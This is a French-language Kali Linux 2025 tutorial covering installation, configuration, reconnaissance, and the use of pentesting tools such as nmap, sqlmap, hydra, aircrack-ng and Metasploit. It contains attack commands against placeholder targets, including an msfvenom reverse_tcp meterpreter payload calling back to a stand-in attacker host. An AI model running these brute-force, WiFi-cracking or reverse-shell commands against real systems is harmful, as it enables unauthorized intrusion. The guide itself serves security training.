# 📘 Documentation Kali Linux 2025

> Guide complet pour maîtriser Kali Linux 2025 - Distribution Linux de cybersécurité et de pen-testing.

![Kali Linux Logo](images/kali_logo.png)

**Version** : 2025.1  
**Dernière mise à jour** : Avril 2026  
**Auteur** : Security Team

---

## 📋 Table des matières

- [🎯 Introduction](#-introduction)
- [🚀 Installation](#-installation)
- [⚙️ Configuration initiale](#️-configuration-initiale)
- [🛠️ Outils Essentiels](#️-outils-essentiels)
- [🔍 Reconnaissance](#-reconnaissance)
- [🔐 Tests de sécurité](#-tests-de-sécurité)
- [🌐 Outils réseau](#-outils-réseau)
- [📦 Gestion des packages](#-gestion-des-packages)
- [💻 Ligne de commande](#-ligne-de-commande)
- [🐛 Dépannage](#-dépannage)
- [📚 Ressources](#-ressources)

---

## 🎯 Introduction

Kali Linux est une distribution Linux basée sur Debian, spécialement conçue pour les professionnels de la sécurité informatique, les testeurs de pénétration (pentesting) et les chercheurs en cybersécurité.

### Caractéristiques principales

| Feature | Description |
|---------|-------------|
| **OS** | Linux basé sur Debian |
| **Noyau** | Linux 6.x+ |
| **Desktop Environments** | GNOME, Xfce, KDE, Openbox |
| **Outils** | 600+ outils de pentest pré-installés |
| **Architecture** | x86_64, ARM, VMware, Docker |
| **Licence** | GPL |

### Cas d'usage

✅ Tests de pénétration autorisés  
✅ Audits de sécurité  
✅ Forensique numérique  
✅ Recherche en cybersécurité  
✅ Analyse de malwares  
✅ Tests de vulnérabilités  

---

## 🚀 Installation

### Prérequis

- **CPU** : 1 GHz minimum (2 GHz recommandé)
- **RAM** : 2 GB minimum (4 GB+ recommandé)
- **Disque** : 20 GB minimum (60 GB+ recommandé)
- **Support** : DVD, USB, ou machine virtuelle
- **Accès** : Droits administrateur

### Méthodes d'installation

#### 1️⃣ Installation sur USB

```bash
# Télécharger l'ISO
wget https://cdimage.kali.org/kali-2025.1/kali-linux-2025.1-live-amd64.iso

# Identifier l'USB
lsblk

# Créer l'image bootable (Linux/Mac)
sudo dd if=kali-linux-2025.1-live-amd64.iso of=/dev/sdX bs=4M status=progress

# Ou utiliser Etcher (GUI)
balena-etcher-x.x.x-linux-x64.zip
```

#### 2️⃣ Installation sur machine virtuelle

```bash
# VirtualBox
- Créer VM : 4GB RAM, 60GB disque
- Attacher ISO Kali
- Boot et suivre l'installation

# VMware
- Créer VM personnalisée
- Sélectionner Linux > Debian 11.x
- Attacher ISO et installer
```

#### 3️⃣ Installation dual-boot

```bash
# 1. Partition le disque
sudo fdisk /dev/sda

# 2. Créer partitions
# - /boot : 512 MB (ext4)
# - /     : 30 GB (ext4)
# - /home : reste (ext4)

# 3. Installer GRUB
sudo grub-install /dev/sda
sudo update-grub
```

### Post-installation

```bash
# Mettre à jour le système
sudo apt update && sudo apt full-upgrade -y

# Installer les outils recommandés
sudo apt install -y build-essential linux-headers-$(uname -r)

# Vérifier la version
cat /etc/os-release
```

---

## ⚙️ Configuration initiale

### Utilisateurs et permissions

```bash
# Ajouter nouvel utilisateur
sudo useradd -m -s /bin/bash nomutilisateur
sudo passwd nomutilisateur

# Ajouter aux groupes sudo et docker
sudo usermod -aG sudo,docker nomutilisateur

# Lister les utilisateurs
cut -d: -f1 /etc/passwd
```

### Réseau

```bash
# Vérifier la configuration IP
ip addr show
ifconfig

# Configuration statique (Netplan)
sudo nano /etc/netplan/01-netcfg.yaml
```

```yaml
network:
  version: 2
  ethernets:
    eth0:
      dhcp4: true
```

```bash
# Appliquer les changements
sudo netplan apply

# Tester la connectivité
ping 8.8.8.8
```

### SSH

```bash
# Installer SSH
sudo apt install -y openssh-server openssh-client

# Activer et démarrer
sudo systemctl enable ssh
sudo systemctl start ssh

# Vérifier le status
sudo systemctl status ssh

# Générer clés SSH
ssh-keygen -t ed25519 -C "user@kali"
```

### Pare-feu

```bash
# Installer UFW
sudo apt install -y ufw

# Activer les règles de base
sudo ufw enable
sudo ufw default deny incoming
sudo ufw default allow outgoing

# Autoriser SSH
sudo ufw allow 22/tcp

# Status
sudo ufw status
```

---

## 🛠️ Outils Essentiels

### Categories d'outils

#### 🎯 Reconnaissance

| Outil | Fonction |
|-------|----------|
| **Nmap** | Scan de ports et découverte de services |
| **Shodan** | Moteur de recherche pour IoT/serveurs |
| **TheHarvester** | Extraction d'informations OSINT |
| **Whois** | Information sur les domaines |
| **Dig/Nslookup** | Queries DNS |

#### 🔓 Exploitation

| Outil | Fonction |
|-------|----------|
| **Metasploit** | Framework d'exploitation complet |
| **Burp Suite** | Tests de sécurité web |
| **SQLMap** | Tests d'injection SQL |
| **ExifTool** | Extraction de métadonnées |
| **Aircrack-ng** | Cracking WiFi |

#### 🔐 Cryptographie

| Outil | Fonction |
|-------|----------|
| **John the Ripper** | Cracking de mots de passe |
| **Hashcat** | Cracking GPU-accéléré |
| **OpenSSL** | Outils cryptographiques |
| **GPG** | Chiffrement/signature |

#### 🖥️ Système & Réseau

| Outil | Fonction |
|-------|----------|
| **Wireshark** | Analyse de paquets réseau |
| **tcpdump** | Capture de paquets CLI |
| **Proxychains** | Routage via proxies |
| **Tor** | Anonymisation réseau |

### Installation des outils

```bash
# Installation avec apt
sudo apt install -y nmap wireshark burpsuite metasploit-framework

# Installation avec git
git clone https://github.com/tool/name.git
cd name
./install.sh

# Avec pip (Python)
pip3 install nom-du-package

# Avec npm (Node.js)
npm install -g nom-du-package
```

---

## 🔍 Reconnaissance

> Première phase d'un test de pénétration - collecte d'informations sur la cible

![Reconnaissance Tools](images/nmap_scan.png)

### OSINT (Open Source Intelligence)

```bash
# TheHarvester - Collecte d'informations
theHarvester -d target.com -b google

# Whois lookup
whois target.com
whois 192.168.1.1

# DNS enumeration
nslookup target.com
dig target.com
dig -x 192.168.1.1

# Reverse DNS
nslookup 8.8.8.8
```

### Scan de ports

```bash
# Scan basique
nmap target.com

# Scan complet
nmap -sV -sC -O -A target.com

# Scan rapide
nmap -F target.com

# Scan agressif
nmap -T4 -p- target.com

# Scan spécifique
nmap -p 80,443,8080 target.com

# Scan avec scripts NSE
nmap --script vuln target.com

# Scan UDP
nmap -sU -p 53,161,162 target.com
```

### Enumération de services

```bash
# HTTP/HTTPS
curl -I http://target.com
wget http://target.com/robots.txt

# SMB
nmap -p 445 --script smb-enum-shares target.com
smbclient -L \\\\target.com

# FTP
nmap -p 21 -sV target.com
ftp target.com

# SNMP
snmpwalk -c public -v 1 target.com

# SSH
ssh -v user@target.com
```

---

## 🔐 Tests de sécurité

> Phase active du pen-testing - exploitation et validation des vulnérabilités

![Metasploit Framework](images/metasploit_framework.png)

### Tests Web

![Burp Suite Interface](images/burp_suite.png)

```bash
# SQLMap - Injection SQL
sqlmap -u "http://target.com/page.php?id=1" --dbs

# XSS scanning
nikto -h http://target.com

# Directory brute force
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt

# Subdomain enumeration
sublist3r -d target.com
```

### Tests sans fil (WiFi)

```bash
# Mettre carte en mode monitor
sudo airmon-ng start wlan0

# Scan des réseaux
sudo airodump-ng wlan0mon

# Capture de handshake WPA
sudo airodump-ng -c 6 --bssid XX:XX:XX:XX:XX:XX -w capture wlan0mon

# Cracking
sudo aircrack-ng -w wordlist.txt capture-01.cap
```

### Tests de mot de passe

```bash
# John the Ripper
john --format=sha512crypt hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Hashcat
hashcat -m 1400 hashes.txt wordlist.txt

# Hydra - Attaques par force brute
hydra -l admin -P wordlist.txt ssh://target.com
hydra -L users.txt -P pass.txt ftp://target.com
```

### Métasploit

```bash
# Lancer Metasploit
msfconsole

# Dans msfconsole
> search exploit/type
> use exploit/path/to/exploit
> set RHOSTS target.com
> set LHOST attacker.com
> set LPORT 4444
> run

# Générer payload
msfvenom -p windows/meterpreter/reverse_tcp LHOST=attacker.com LPORT=4444 -f exe -o shell.exe
```

---

## 🌐 Outils réseau

> Analyse et manipulation du trafic réseau

![Wireshark Capture](images/wireshark_capture.png)

### Analyse de paquets

```bash
# Wireshark (GUI)
wireshark

# Tcpdump (CLI)
sudo tcpdump -i eth0
sudo tcpdump -i eth0 -w capture.pcap
sudo tcpdump -r capture.pcap

# Filtres Wireshark/Tcpdump
tcp.port == 80
http
dns
tcp.flags.syn==1
ip.src == 192.168.1.1
```

### Proxy & Man-in-the-middle

```bash
# Proxychains
proxychains4 -f config.conf nmap target.com

# Burp Suite
burpsuite

# MITM Attack
sudo ettercap -G
```

### Tor & Anonymisation

```bash
# Installer Tor
sudo apt install -y tor

# Démarrer Tor
sudo systemctl start tor

# Vérifier IP anonyme
curl https://api.ipify.org

# Via Proxychains
proxychains4 curl https://api.ipify.org
```

---

## 📦 Gestion des packages

### APT (Advanced Package Tool)

```bash
# Mettre à jour les index
sudo apt update

# Mettre à jour les packages
sudo apt upgrade

# Mise à jour complète (avec changements de dépendances)
sudo apt full-upgrade

# Installer un package
sudo apt install nom-package

# Installer depuis un fichier .deb
sudo apt install ./package.deb

# Supprimer un package
sudo apt remove nom-package

# Purger un package (y compris config)
sudo apt purge nom-package

# Nettoyer le cache
sudo apt autoclean
sudo apt clean
sudo apt autoremove

# Rechercher un package
apt search nom-package
apt-cache search nom-package

# Vérifier les updates disponibles
apt list --upgradable
```

### Repositories

```bash
# Ajouter un repository PPA
sudo add-apt-repository ppa:user/ppa-name

# Ajouter un repository personnalisé
sudo nano /etc/apt/sources.list

# Ou créer un fichier dans sources.list.d/
sudo nano /etc/apt/sources.list.d/custom.list
# Format: deb https://repo.url/debian bullseye main

# Ajouter clé GPG
wget -qO - https://repo.url/pubkey.gpg | sudo apt-key add -

# Ou avec gpg
sudo gpg --keyserver keyserver.ubuntu.com --recv-keys KEYID
sudo gpg --export KEYID | sudo apt-key add -

# Mettre à jour
sudo apt update
```

---

## 💻 Ligne de commande

> Maîtrise du shell Linux pour les opérations avancées

![Terminal Commands](images/terminal_commands.png)

### Navigation & Fichiers

```bash
# Navigation
pwd                                 # Répertoire courant
ls -la                              # Lister fichiers (détails)
cd /chemin                          # Changer répertoire
mkdir -p dir/subdir                 # Créer répertoires
cp -r source dest                   # Copier
mv source dest                      # Déplacer/Renommer
rm -rf dossier                      # Supprimer
chmod 755 file                      # Changer permissions
chown user:group file               # Changer propriétaire

# Recherche
find / -name "*.txt"                # Chercher fichiers
locate fichier                      # Chercher avec index
grep "pattern" file                 # Rechercher dans texte
grep -r "pattern" .                 # Rechercher récursivement
```

### Utilisateurs & Permissions

```bash
# Utilisateurs actuels
whoami
id

# Devenir root
sudo su
su - root

# Changer mot de passe
passwd

# Sudo sans mot de passe (à utiliser avec prudence)
sudo visudo
# Ajouter: %sudo ALL=(ALL) NOPASSWD: ALL
```

### Processes & Services

```bash
# Lister les processus
ps aux
ps -ef | grep name

# Processus en temps réel
top
htop

# Tuer un processus
kill PID
killall nomprocess

# Services
sudo systemctl start service
sudo systemctl stop service
sudo systemctl restart service
sudo systemctl enable service
sudo systemctl disable service
sudo systemctl status service
```

### Réseau

```bash
# Configuration
ip addr show
ifconfig
ip route show

# Tests de connectivité
ping target.com
traceroute target.com
mtr target.com

# Ports ouverts
netstat -tlnp
ss -tlnp
lsof -i

# DNS
nslookup domain.com
dig domain.com
host domain.com
```

### Compression & Archives

```bash
# TAR
tar -czf archive.tar.gz dossier/       # Créer
tar -xzf archive.tar.gz                # Extraire

# ZIP
zip -r archive.zip dossier/            # Créer
unzip archive.zip                      # Extraire

# 7-Zip
7z a archive.7z file                   # Créer
7z x archive.7z                        # Extraire
```

---

## 🐛 Dépannage

### Problèmes courants

#### 1. Pas de connectivité réseau

```bash
# Vérifier l'interface
ip link show

# Activer l'interface
sudo ip link set eth0 up

# Redémarrer le service réseau
sudo systemctl restart networking

# DHCP
sudo dhclient eth0

# Vérifier la gateway
ip route show
```

#### 2. Permission denied

```bash
# Vérifier les permissions
ls -l file

# Ajouter permission exécution
chmod +x file

# Ajouter au groupe sudo
sudo usermod -aG sudo username
```

#### 3. Disque plein

```bash
# Vérifier l'espace disque
df -h
du -sh *

# Nettoyer les packages
sudo apt autoclean
sudo apt clean
sudo apt autoremove

# Vérifier logs
du -sh /var/log/*
sudo journalctl --vacuum=200M
```

#### 4. Problèmes de SSH

```bash
# Vérifier le service
sudo systemctl status ssh

# Redémarrer SSH
sudo systemctl restart ssh

# Tester la connexion
ssh -v user@host

# Vérifier les clés
cat ~/.ssh/id_rsa.pub
```

#### 5. Metasploit ne démarre pas

```bash
# Vérifier les services
sudo systemctl status postgresql

# Démarrer PostgreSQL
sudo systemctl start postgresql

# Initialiser la base de données
sudo msfdb init

# Lancer msfconsole
msfconsole
```

### Commandes de diagnostic

```bash
# Vérifier la santé du système
systemd-analyze
systemd-analyze blame

# Journaux système
sudo journalctl -n 50              # Derniers 50 logs
sudo journalctl -u service -n 30   # Logs d'un service

# Informations système
uname -a
lsb_release -a
cat /proc/cpuinfo
free -h
```

---

## 📚 Ressources

### Documentation officielle

- **Site officiel** : https://www.kali.org
- **Documentation** : https://docs.kali.org
- **Forums** : https://forums.kali.org
- **GitHub** : https://github.com/kali-linux

### Communauté & Apprentissage

- **HackTheBox** : https://www.hackthebox.com
- **TryHackMe** : https://tryhackme.com
- **OWASP** : https://owasp.org
- **PortSwigger Academy** : https://portswigger.net/web-security

### Wordlists & Datasets

```bash
# Rockyou.txt (mot de passe)
/usr/share/wordlists/rockyou.txt

# Dirb (répertoires web)
/usr/share/wordlists/dirb/

# Common (énumération)
/usr/share/wordlists/dirb/common.txt
```

### Livre recommandés

- 🎓 "The Web Application Hacker's Handbook"
- 🎓 "Penetration Testing"
- 🎓 "The Hacker Playbook"
- 🎓 "Metasploit: The Penetration Tester's Guide"

### Certifications

- 🏆 CEH (Certified Ethical Hacker)
- 🏆 OSCP (Offensive Security Certified Professional)
- 🏆 GPEN (GIAC Penetration Tester)
- 🏆 ECPPT (eLearnSecurity Certified Professional Penetration Tester)

---

## ⚠️ Disclaimer

Cette documentation est fournie à titre informatif uniquement. Le pentesting et les tests de sécurité **doivent toujours** être effectués avec une autorisation explicite écrite. L'utilisation non autorisée d'outils de test de sécurité est **illégale**.

**Utilisez Kali Linux de manière responsable et éthique.**

---

## 📝 Licence

Ce guide est sous licence CC-BY-SA 4.0

---

**Dernière mise à jour** : Avril 2026  
**Mainteneur** : Security Documentation Team  
**Feedback** : Proposez vos améliorations via GitHub Issues
